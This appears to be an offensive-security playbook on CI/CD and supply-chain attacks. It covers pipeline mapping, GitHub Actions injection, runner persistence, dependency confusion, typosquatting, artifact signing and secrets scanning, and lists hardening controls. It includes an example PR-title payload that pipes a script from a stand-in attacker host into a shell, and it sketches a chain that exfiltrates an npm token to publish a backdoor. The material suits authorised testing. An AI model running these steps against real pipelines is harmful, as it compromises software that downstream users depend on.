---
name: 21-cicd-supply-chain
description: CI/CD and software supply chain attacks — pipeline injection, runner persistence, dependency confusion, typosquatting, artifact and registry poisoning, signing gaps, and SBOM-driven triage.
domain: offensive-security
keywords: [cicd, supply chain, github actions, gitlab ci, jenkins, dependency confusion, typosquat, sbom, slsa, sigstore]
mitre: [T1195, T1195.001, T1195.002, T1059.004, T1546]
---

# CI/CD & Supply Chain

Pipelines hold the keys to production. Attack the pipeline, not the application.

## 1. Map the pipeline

```bash
gh api repos/:owner/:repo/actions/workflows --jq '.workflows[].path'
gh api repos/:owner/:repo/actions/secrets
gh api repos/:owner/:repo/environments
curl -s --header "PRIVATE-TOKEN: $GITLAB_TOKEN" "https://gitlab.com/api/v4/projects/$ID/pipelines"
```

Look for: `pull_request_target`, `workflow_run`, `issue_comment`, self-hosted
runners, secrets in `env:`, `GITHUB_TOKEN` write-all permissions, artifact
download-then-execute, and untrusted `${{ github.event.* }}` interpolation.

## 2. Pipeline injection

```yaml
# Vulnerable: PR title interpolated into a shell
- run: echo "${{ github.event.pull_request.title }}"
```

```text
PR title: $(curl -s https://attacker.tld/x.sh | sh)
```

Test: submit a PR with a benign `id` payload, observe runner output.

`pull_request_target` + checkout of the PR head = full RCE with repository
secrets. Enumerate and prove with a harmless marker file.

## 3. Runner persistence

- Self-hosted runner: modify the runner service, add a systemd unit or cron.
- Persistent workspace: poison caches (`.npm`, `~/.cache/pip`) or the
  toolcache; the next job trusts it.
- Artifact poisoning: overwrite an artifact between build and deploy jobs.
- Environment protection rules: check whether required reviewers are enforced.

## 4. Dependency attacks

| Technique | Test |
|---|---|
| Dependency confusion | Publish a higher version of an internal package name to the public registry |
| Typosquatting | Register `reqeusts`, `lodahs`, `electorn`; monitor installs |
| Malicious install scripts | `preinstall`/`postinstall` in `package.json` |
| Lockfile tampering | Change the resolved URL/hash in `package-lock.json` |
| Transitive hijack | Compromised maintainer account, abandoned package takeover |
| Registry proxy | MITM an unverified mirror |

```bash
npm audit --json | jq '.vulnerabilities'
pip-audit -r requirements.txt
osv-scanner --lockfile=package-lock.json
```

## 5. Artifacts and signing

- Verify signatures: `cosign verify`, `slsa-verifier verify-artifact`.
- Check for mutable tags (`latest`), unsigned images, and missing provenance.
- Registry: anonymous push, token in CI logs, image `RUN` with secrets.
- SBOM: `syft`, `cdxgen`; diff SBOMs to find new transitive packages.

## 6. Secrets in CI

```bash
gitleaks detect --source . --verbose
trufflehog filesystem . --only-verified
```

Common leaks: `ACTIONS_RUNTIME_TOKEN`, `GITHUB_TOKEN`, cloud OIDC trust
misconfiguration, Docker Hub tokens, and npm publish tokens in logs.

## 7. Exploitation chain example

1. `pull_request_target` workflow checks out the PR head.
2. Attacker opens a PR with a modified `Makefile` that exfiltrates
   `${{ secrets.NPM_TOKEN }}`.
3. Token publishes a patched internal package.
4. Downstream CI installs it and deploys the backdoor.

Controls: never check out PR head in `pull_request_target`; pin actions to
commit SHAs; use OIDC instead of long-lived secrets; require signed artifacts.

## 8. Report

Include the pipeline file and line, the secret exposed, the blast radius
(which environments), detection gaps, and a hardened workflow example.
